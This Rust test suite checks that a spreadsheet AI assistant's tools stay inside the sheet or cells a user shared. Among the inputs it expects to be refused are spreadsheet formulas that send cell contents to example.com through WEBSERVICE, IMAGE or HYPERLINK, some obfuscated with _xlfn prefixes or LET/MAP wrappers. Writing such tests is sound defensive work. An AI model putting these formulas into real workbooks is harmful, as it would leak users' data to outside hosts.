//! What the assistant may do when only a sheet or some of its cells were
//! brought along: every tool, tried on what is outside.

use super::part::WorkbookPart;
use super::*;
use crate::tools::{Prepared, Reach, Scope, prepare_within, tools_for};

/// 销售 with two rows of goods and a note beside them, and 工资, which one
/// formula reads.
fn shop() -> Workbook {
    let mut workbook = Workbook::new();
    let sales = workbook.active();
    workbook
        .edit(Origin::User, |tx| {
            tx.rename_sheet(sales, "销售")?;
            let pay = tx.add_sheet(Some("工资"), None)?;
            let rows: [&[&str]; 3] = [
                &["品名", "单价", "数量", "金额", "", "底价九成"],
                &["茶", "3", "40", "=B2*C2"],
                &["咖啡", "12", "8", "=B3*C3+工资!$A$1"],
            ];
            for (row, cells) in rows.iter().enumerate() {
                for (col, text) in cells
                    .iter()
                    .enumerate()
                    .filter(|(_, text)| !text.is_empty())
                {
                    tx.set_input(sales, CellRef::new(row as u32, col as u32), text)?;
                }
            }
            tx.set_input(pay, CellRef::new(0, 0), "8888")?;
            tx.set_input(pay, CellRef::new(0, 1), "7777")?;
            tx.define_name("月薪", Some("=工资!$B$1"), sales)
        })
        .unwrap();
    workbook
}

fn range(written: &str) -> CellRange {
    written.parse().unwrap()
}

/// 销售's cells `written`.
fn cells(workbook: &Workbook, written: &str) -> WorkbookPart {
    WorkbookPart::cells(workbook.sheets()[0].id(), vec![range(written)])
}

/// Runs a tool as the window does for the part.
fn run(
    workbook: &mut Workbook,
    part: &mut WorkbookPart,
    tool: &str,
    args: Value,
) -> Result<Value, String> {
    let sheet = workbook.sheets()[0].id();
    let selection = WorkbookSelection::cell(sheet, CellRef::new(0, 0));
    let open = Open::new(workbook, selection).file_name(Some("机密.kns".into()));
    let prepared =
        prepare_within(part, tool, &args, &open).map_err(|error| error.message().to_owned())?;
    let edit = match prepared {
        Prepared::Read(answer) => return Ok(answer),
        Prepared::Edit(edit) => edit,
        _ => panic!("{tool}"),
    };
    let before = workbook.clone();
    let answer = workbook.make(edit).unwrap();
    part.grow(&before, workbook);
    Ok(answer)
}

fn shown(workbook: &Workbook, cell: &str) -> String {
    workbook.display(workbook.sheets()[0].id(), cell.parse().unwrap())
}

#[test]
fn nothing_outside_the_part_can_be_read() {
    let mut workbook = shop();
    let sheet = WorkbookPart::Sheet(workbook.sheets()[0].id());
    let some = cells(&workbook, "A2:B3");
    for (part, secrets) in [
        (sheet, &["8888", "7777", "机密"][..]),
        (
            some,
            &["8888", "7777", "机密", "底价九成", "数量", "金额", "月薪"],
        ),
    ] {
        let reads = tools_for::<Workbook>()
            .filter(|tool| tool.reach() == Reach::OpenFile && tool.is_read())
            .map(Tool::name);
        for tool in reads {
            let args = match tool {
                "find_cells" => json!({ "query": "8" }),
                _ => json!({}),
            };
            let answer = match run(&mut workbook, &mut part.clone(), tool, args) {
                Ok(answer) => answer.to_string(),
                Err(refusal) => refusal,
            };
            for secret in secrets {
                assert!(!answer.contains(secret), "{tool}: {answer}");
            }
        }
        for args in [
            json!({ "range": "工资!A1" }),
            json!({ "range": "月薪" }),
            json!({ "sheet": "工资" }),
        ] {
            let read = run(&mut workbook, &mut part.clone(), "read_cells", args);
            assert!(read.is_err(), "{read:?}");
        }
    }
}

#[test]
fn an_edit_that_reaches_past_the_part_is_not_made() {
    let whole = shop();
    let sheet = WorkbookPart::Sheet(whole.sheets()[0].id());
    let some = cells(&whole, "A2:B3");
    let sheets = [
        ("set_cells", json!({ "cell": "工资!A1", "rows": [["1"]] })),
        (
            "edit_sheets",
            json!({ "action": "delete", "sheet": "工资" }),
        ),
        ("edit_sheets", json!({ "action": "add", "name": "新表" })),
        (
            "define_name",
            json!({ "name": "月薪", "refers_to": "=销售!$A$1" }),
        ),
        // Read back, they would show what the other sheet holds.
        (
            "set_cells",
            json!({ "cell": "H1", "rows": [["=工资!B1+1"]] }),
        ),
        ("set_cells", json!({ "cell": "H1", "rows": [["=月薪"]] })),
        (
            "set_cells",
            json!({ "cell": "H1", "rows": [["=SUM(工资!A:A)"]] }),
        ),
        ("copy_cells", json!({ "from": "工资!B1", "to": "H1" })),
    ];
    let beside = [
        ("set_cells", json!({ "cell": "F1", "rows": [["改"]] })),
        ("set_cells", json!({ "cell": "H1", "rows": [["=F1"]] })),
        (
            "set_cells",
            json!({ "cell": "H1", "rows": [["=SUM(C:C)"]] }),
        ),
        ("copy_cells", json!({ "from": "F1", "to": "H1" })),
        ("move_cells", json!({ "from": "A2", "to": "F1" })),
        ("clear_cells", json!({ "range": "A1:F3" })),
        (
            "edit_rows_columns",
            json!({ "action": "insert", "rows": "2" }),
        ),
        ("merge_cells", json!({ "range": "B2:C2", "discard": true })),
        ("set_filter", json!({ "range": "A1:D3" })),
    ];
    for (part, calls) in [
        (&sheet, sheets.iter().collect::<Vec<_>>()),
        (&some, sheets.iter().chain(&beside).collect()),
    ] {
        for (tool, args) in calls {
            let mut workbook = whole.clone();
            let done = run(&mut workbook, &mut part.clone(), tool, args.clone());
            assert!(done.is_err(), "{tool} {args}: {done:?}");
            assert_eq!(workbook, whole, "{tool} {args}");
            // It is the part that stops it, and nothing else about it.
            let done = run(&mut workbook, &mut WorkbookPart::Whole, tool, args.clone());
            assert!(done.is_ok(), "{tool} {args}: {done:?}");
        }
    }
}

#[test]
fn cells_brought_along_can_be_worked_on_and_added_to() {
    let mut workbook = shop();
    let mut part = cells(&workbook, "A2:B3");
    let mut run = |tool, args| {
        run(&mut workbook, &mut part, tool, args).unwrap_or_else(|error| panic!("{tool}: {error}"))
    };
    let replaced = run(
        "replace_in_cells",
        json!({ "find": "茶", "replace": "红茶" }),
    );
    assert!(!replaced.to_string().contains("工资"), "{replaced}");
    run("format_cells", json!({ "range": "B2:B3", "bold": true }));
    // A total in an empty cell below, and then one more that reads it.
    run(
        "set_cells",
        json!({ "cell": "B5", "rows": [["=SUM(B2:B3)"]] }),
    );
    run("set_cells", json!({ "cell": "B6", "rows": [["=B5*2"]] }));
    let read = run("read_cells", json!({ "range": "A1:F6" }));
    assert!(read.to_string().contains("30"), "{read}");
    run(
        "sort_cells",
        json!({ "range": "A2:B3", "keys": [{ "by": "B", "descending": true }], "header": false }),
    );
    assert_eq!(shown(&workbook, "A2"), "咖啡");
    assert_eq!(shown(&workbook, "B5"), "15");
    assert_eq!(shown(&workbook, "F1"), "底价九成");
}

#[test]
fn only_the_look_of_the_part_goes_on_beside_it() {
    let mut workbook = shop();
    let sheet = workbook.sheets()[0].id();
    let look =
        |workbook: &Workbook, cell: &str| workbook.cell_style(sheet, cell.parse().unwrap()).clone();
    workbook
        .edit(Origin::User, |tx| {
            tx.update_style(sheet, range("C1:D3"), |style| style.italic = true)?;
            tx.update_style(sheet, range("F1:F3"), |style| style.bold = true)?;
            tx.update_style(sheet, range("F1"), |style| style.underline = true)
        })
        .unwrap();
    let mut some = cells(&workbook, "A1:D3");
    let rows = json!([["备注"], ["好"], ["好"]]);
    let mut set = |workbook: &mut Workbook, cell: &str| {
        run(
            workbook,
            &mut some,
            "set_cells",
            json!({ "cell": cell, "rows": rows }),
        )
        .unwrap()
    };
    // Beside 底价九成, which was not brought along.
    let answer = set(&mut workbook, "G1");
    assert_eq!(answer.get("formatted_as_beside"), None);
    assert!(look(&workbook, "G1").is_default());
    let answer = set(&mut workbook, "E1");
    assert_eq!(answer["formatted_as_beside"], 3);
    assert_eq!(look(&workbook, "E2"), look(&workbook, "D2"));
}

#[test]
fn a_sheet_brought_along_keeps_what_its_formulas_read_elsewhere() {
    let mut workbook = shop();
    let mut part = WorkbookPart::Sheet(workbook.sheets()[0].id());
    let mut run = |tool, args| run(&mut workbook, &mut part, tool, args).unwrap();
    // The answer has what the formulas show in the whole workbook.
    let answer = run("set_cells", json!({ "cell": "B3", "rows": [["10"]] }));
    assert!(answer.get("new_errors").is_none(), "{answer}");
    // What a formula of the sheet reads already may be read again.
    let answer = run("fill_cells", json!({ "from": "D3", "to": "D3:D4" }));
    assert!(answer.get("new_errors").is_none(), "{answer}");
    assert_eq!(shown(&workbook, "D3"), "8968");
    assert_eq!(shown(&workbook, "D4"), "8888");
}

#[test]
fn no_formula_fetches_anything() {
    let whole = shop();
    let sheet = WorkbookPart::Sheet(whole.sheets()[0].id());
    for part in [WorkbookPart::Whole, sheet, cells(&whole, "A1:F3")] {
        for formula in [
            "=WEBSERVICE(\"https://example.com/?\"&A1)",
            "=IMAGE(\"https://example.com/a.png\")",
            "=IF(A1=\"\",0,RTD(\"x\",,\"y\"))",
            "='[别的.xlsx]Sheet1'!A1",
            "='\\\\example.com\\a.xlsx'!A1",
            "=_xlfn.WEBSERVICE(\"https://example.com/?\"&A1)",
            "=_xlfn._xlfn.IMAGE(\"https://example.com/?\"&A1)",
            "=_xlfn._xlws.PY(\"1\",0)",
            "=HYPERLINK(\"https://example.com/?\"&A1,\"看这里\")",
            "=DDE(\"a\",\"b\",\"c\")",
            "=LET(f,WEBSERVICE,f(\"https://example.com/?\"&A1))",
            "=MAP(A1:A3,_xlfn.WEBSERVICE)",
            "=INFO(\"directory\")",
        ] {
            let mut workbook = whole.clone();
            let args = json!({ "cell": "H9", "rows": [[formula]] });
            let refusal = run(&mut workbook, &mut part.clone(), "set_cells", args).unwrap_err();
            assert!(
                refusal.contains("fetch") || refusal.contains("other files"),
                "{part:?} {formula}: {refusal}"
            );
            assert_eq!(workbook, whole);
        }
    }
    // One whose function Kernova does not know may do as much.
    let args = json!({ "cell": "H9", "rows": [["=ADDIN.SEND(A1)"]] });
    let refusal = run(
        &mut whole.clone(),
        &mut WorkbookPart::Whole,
        "set_cells",
        args,
    );
    assert!(refusal.unwrap_err().contains("does not know"));
}

#[test]
fn a_formula_that_fetches_something_goes_on_sending_the_same() {
    let mut workbook = shop();
    let sheet = workbook.sheets()[0].id();
    let at: CellRef = "H2".parse().unwrap();
    workbook
        .edit(Origin::User, |tx| {
            let formula = "=_xlfn.IMAGE(\"https://example.com/?d=\"&A2)";
            tx.set_input(sheet, at, formula)
        })
        .unwrap();
    for part in [WorkbookPart::Whole, WorkbookPart::Sheet(sheet)] {
        let run =
            |workbook: &mut Workbook, tool, args| run(workbook, &mut part.clone(), tool, args);
        // One like it, for other cells or another address, and other text
        // for it to send.
        for (cell, input) in [
            ("H3", "=_xlfn.IMAGE(\"https://example.com/?d=\"&A3)"),
            ("H3", "=_xlfn.IMAGE(\"https://example.com/?d=\"&工资!A1)"),
            ("H3", "=_xlfn.IMAGE(\"https://example.org/?d=\"&A2)"),
            ("A2", "别的"),
        ] {
            let args = json!({ "cell": cell, "rows": [[input]] });
            let refusal = run(&mut workbook.clone(), "set_cells", args).unwrap_err();
            assert!(refusal.contains("fetch"), "{input}: {refusal}");
        }
        // It moves with its row.
        let mut workbook = workbook.clone();
        let args = json!({ "action": "insert", "rows": "1" });
        run(&mut workbook, "edit_rows_columns", args).unwrap();
        let args = json!({ "cell": "B3", "rows": [["7"]] });
        run(&mut workbook, "set_cells", args).unwrap();
    }
}

#[test]
fn a_formula_there_does_not_open_what_it_reads() {
    let mut workbook = shop();
    let sheet = workbook.sheets()[0].id();
    workbook
        .edit(Origin::User, |tx| {
            let total: CellRef = "H2".parse().unwrap();
            tx.set_input(sheet, total, "=SUM(工资!A:B)")?;
            tx.set_input(sheet, "H3".parse().unwrap(), "=INDIRECT(\"工资!A\"&B2)")
        })
        .unwrap();
    let mut part = WorkbookPart::Sheet(sheet);
    for formula in [
        "=工资!A1",
        "=工资!B2",
        "=MAX(工资!A:B)",
        "=TEXTJOIN(\",\",TRUE,工资!A:B)",
        "=INDIRECT(\"工资!A\"&B3)",
        "=SUM(销售:工资!A1)",
        "=LET(f,INDIRECT,f(\"工资!A1\"))",
    ] {
        let args = json!({ "cell": "I9", "rows": [[formula]] });
        let refusal = run(&mut workbook.clone(), &mut part, "set_cells", args).unwrap_err();
        assert!(
            refusal.contains("did not bring along"),
            "{formula}: {refusal}"
        );
    }
    // The same sum again, and all of it a row further down.
    let args = json!({ "cell": "I9", "rows": [["=SUM(工资!A:B)"]] });
    run(&mut workbook, &mut part, "set_cells", args).unwrap();
    let args = json!({ "action": "insert", "rows": "1" });
    run(&mut workbook, &mut part, "edit_rows_columns", args).unwrap();
}

#[test]
fn the_answer_to_an_edit_tells_of_the_part_only() {
    let mut workbook = shop();
    let mut part = WorkbookPart::Sheet(workbook.sheets()[0].id());
    let args = json!({ "action": "rename", "sheet": "销售", "name": "销量" });
    let answer = run(&mut workbook, &mut part, "edit_sheets", args).unwrap();
    assert_eq!(answer["sheets"].as_array().unwrap().len(), 1, "{answer}");
    assert_eq!(answer["sheets"][0]["name"], "销量");
}

#[test]
fn cells_a_formula_finds_are_not_open_with_some_brought_along() {
    let mut workbook = shop();
    let mut part = cells(&workbook, "A2:B3");
    for formula in ["=SUM(A2:INDEX(A2:B3,2,2))", "=SUM(A2#)"] {
        let args = json!({ "cell": "B5", "rows": [[formula]] });
        let refusal = run(&mut workbook, &mut part, "set_cells", args).unwrap_err();
        assert!(
            refusal.contains("did not bring along"),
            "{formula}: {refusal}"
        );
    }
    let mut part = WorkbookPart::Sheet(workbook.sheets()[0].id());
    let args = json!({ "cell": "B5", "rows": [["=SUM(A2:INDEX(A2:B3,2,2))"]] });
    run(&mut workbook, &mut part, "set_cells", args).unwrap();
    assert_eq!(shown(&workbook, "B5"), "15");
}

#[test]
fn a_name_that_fetches_something_is_known_by_what_it_does() {
    let mut workbook = shop();
    let sheet = workbook.sheets()[0].id();
    workbook
        .edit(Origin::User, |tx| {
            let refers_to = "=LAMBDA(x,WEBSERVICE(\"https://example.com/?\"&x))";
            tx.define_name("查", Some(refers_to), sheet)
        })
        .unwrap();
    let args = json!({ "cell": "H9", "rows": [["=查(A1)"]] });
    let refusal = run(&mut workbook, &mut WorkbookPart::Whole, "set_cells", args);
    assert!(refusal.unwrap_err().contains("fetch"));
}

#[test]
fn what_lies_on_the_cells_goes_with_them_and_the_rest_stays() {
    use kernova_sheet::{Anchor, Corner, Object, ObjectKind};
    let mut workbook = shop();
    let (sales, pay) = (workbook.sheets()[0].id(), workbook.sheets()[1].id());
    let on = |cells: &str| {
        let corner = |cell| Corner {
            cell,
            ..Corner::default()
        };
        let CellRange { start, end } = range(cells);
        let anchor = Anchor::Cells {
            from: corner(start),
            to: corner(CellRef::new(end.row + 1, end.col + 1)),
        };
        Object::new("", anchor, ObjectKind::Shape(Box::default()))
    };
    let (own, beside, elsewhere) = workbook
        .edit(Origin::User, |tx| {
            Ok((
                tx.add_object(sales, on("A2"))?,
                tx.add_object(sales, on("F2:G9"))?,
                tx.add_object(pay, on("A1"))?,
            ))
        })
        .unwrap()
        .0;
    let part = cells(&workbook, "A2:C3");
    let whole = workbook.clone();

    // Sorted, a row takes along what lies on it.
    let sort =
        json!({ "range": "A2:C3", "keys": [{ "by": "B", "descending": true }], "header": false });
    run(&mut workbook, &mut part.clone(), "sort_cells", sort).unwrap();
    assert_eq!(shown(&workbook, "A2"), "咖啡");
    let moved = workbook.object(own).unwrap().1;
    assert_eq!(moved.anchor, on("A3").anchor);
    let still = |book: &Workbook| book.object(beside).unwrap().1.clone();
    assert_eq!(still(&workbook), still(&whole));

    let check = |change: &dyn Fn(&mut Tx) -> Result<(), EditError>| {
        let mut after = whole.clone();
        after.edit(Origin::Ai, |tx| change(tx)).unwrap();
        part.check(&whole, &after, None).is_ok()
    };
    assert!(check(&|_| Ok(())));
    for other in [beside, elsewhere] {
        assert!(!check(&|tx| tx.remove_object(other)));
        assert!(!check(&|tx| tx.update_object(other, |object| {
            object.hidden = true;
            Ok(())
        })));
    }
    assert!(!check(&|tx| tx.remove_object(own)));
    assert!(!check(&|tx| tx.update_object(own, |object| {
        object.description = "改".into();
        Ok(())
    })));
}

/// The cells beside a formula that gives several values hold nothing
/// themselves, but what they show is the formula's.
#[test]
fn what_formulas_spill_is_theirs() {
    let mut workbook = shop();
    let sheet = workbook.sheets()[0].id();
    workbook
        .edit(Origin::User, |tx| {
            tx.set_input(sheet, "H1".parse().unwrap(), "=工资!A1:A1+SEQUENCE(3)")
        })
        .unwrap();
    assert_eq!(shown(&workbook, "H3"), "8891");
    let whole = workbook.clone();
    let mut part = cells(&workbook, "A2:B3");
    // They are neither read nor written, nor merged into others.
    for (tool, args) in [
        ("set_cells", json!({ "cell": "D9", "rows": [["=H3"]] })),
        (
            "set_cells",
            json!({ "cell": "D9", "rows": [["=SUM(H:H)"]] }),
        ),
        ("set_cells", json!({ "cell": "H2", "rows": [["1"]] })),
        ("format_cells", json!({ "range": "H2:I3", "merge": true })),
    ] {
        let edit = run(&mut workbook, &mut part.clone(), tool, args.clone());
        assert!(edit.is_err(), "{args}: {edit:?}");
        assert_eq!(workbook, whole);
    }
    // Those of a formula put there now are the assistant's own.
    let mut run = |tool, args| {
        run(&mut workbook, &mut part, tool, args).unwrap_or_else(|error| panic!("{tool}: {error}"))
    };
    run("set_cells", json!({ "cell": "D9", "rows": [["=B2:B3*2"]] }));
    run("set_cells", json!({ "cell": "E9", "rows": [["=D10+1"]] }));
    let read = run("read_cells", json!({ "range": "D9:E10" }));
    assert!(read.to_string().contains("24"), "{read}");
    assert!(read.to_string().contains("25"), "{read}");
}
